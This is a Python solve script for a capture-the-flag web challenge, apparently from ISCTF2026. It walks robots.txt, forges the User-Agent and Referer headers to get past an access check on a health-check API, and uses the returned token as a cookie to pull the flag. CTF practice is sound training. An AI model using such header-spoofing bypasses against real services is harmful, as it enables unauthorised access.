#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ISCTF2026 - Web / 王的体检报告  一键解题脚本
目标: http://110.42.47.164:32049

链条:
  1. GET /            -> TIP 指向 robots.txt
  2. GET /robots.txt  -> Disallow: /api/healthcheck, /vip-daycare
  3. GET /api/healthcheck       -> 405, Allow: POST
  4. GET /vip-daycare           -> 页面含内部扫描器名 UtopiaHealthScanner
  5. POST /api/healthcheck      -> UA 校验（无 UA / UA 不对 -> 403）
  6. POST + UA                  -> 仍然 403，提示还检查 Referer
  7. POST + UA + Referer        -> 200，返回 next_target_path / next_target_token
  8. GET /vip-daycare/preview/<path> + Cookie next-target=<token> -> flag

用法: python solve.py [base_url]
"""
import json
import re
import sys

import requests

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://110.42.47.164:32049").rstrip("/")

# 从 /vip-daycare 页面拿到的内部扫描器标识；大小写敏感
SCANNER_UA = "UtopiaHealthScanner"
REFERER_PATH = "/vip-daycare"
PREVIEW_PREFIX = "/vip-daycare/preview/"

FLAG_RE = re.compile(r"ISCTF\{[0-9a-fA-F]{32}\}")


def step(n, msg):
    print("[%d] %s" % (n, msg))


def main():
    s = requests.Session()
    s.headers["User-Agent"] = "Mozilla/5.0"

    print("[*] target = %s" % BASE)

    # --- 1/2. 摸路：robots.txt 里藏着两个 Disallow
    r = s.get(BASE + "/robots.txt", timeout=15)
    step(1, "GET /robots.txt -> %d" % r.status_code)
    for line in r.text.splitlines():
        if line.strip().lower().startswith(("disallow", "allow", "#")):
            print("      %s" % line.strip())

    # --- 3. 确认 405 与 Allow 头
    r = s.get(BASE + "/api/healthcheck", timeout=15)
    step(2, "GET /api/healthcheck -> %d, Allow: %s"
         % (r.status_code, r.headers.get("Allow")))

    # --- 4. 拿扫描器名字
    r = s.get(BASE + REFERER_PATH, timeout=15)
    step(3, "GET %s -> %d" % (REFERER_PATH, r.status_code))
    if SCANNER_UA not in r.text:
        print("      [!] 页面上没找到 %s，请人工确认" % SCANNER_UA)

    # --- 5/6. 只带 UA 会被拒（保留这一步以证明 Referer 也是必需的）
    r = s.post(BASE + "/api/healthcheck",
               headers={"User-Agent": SCANNER_UA}, timeout=15)
    step(4, "POST 仅 UA -> %d" % r.status_code)

    # --- 7. UA + Referer 才放行
    r = s.post(BASE + "/api/healthcheck",
               headers={"User-Agent": SCANNER_UA,
                        "Referer": BASE + REFERER_PATH},
               timeout=15)
    step(5, "POST UA+Referer -> %d" % r.status_code)
    if r.status_code != 200:
        print("      body: %s" % r.text[:300])
        return 1

    data = r.json()
    path = data.get("next_target_path")
    token = data.get("next_target_token")
    print("      next_target_path  = %s" % path)
    print("      next_target_token = %s" % token)
    print("      hint              = Cookie: next-target=<token>")

    # --- 8. 取件：path 必须挂到 /vip-daycare/preview/ 下，不是根路径
    url = BASE + PREVIEW_PREFIX + path
    r = s.get(url, cookies={"next-target": token}, timeout=15)
    step(6, "GET %s -> %d" % (PREVIEW_PREFIX + path, r.status_code))
    print("      %s" % r.text[:400])

    m = FLAG_RE.search(r.text)
    if m:
        print("\n[+] FLAG = %s" % m.group(0))
        return 0

    print("\n[-] 没拿到 flag。常见原因：token 已被用过（一次性），请重跑脚本")
    return 1


if __name__ == "__main__":
    sys.exit(main())
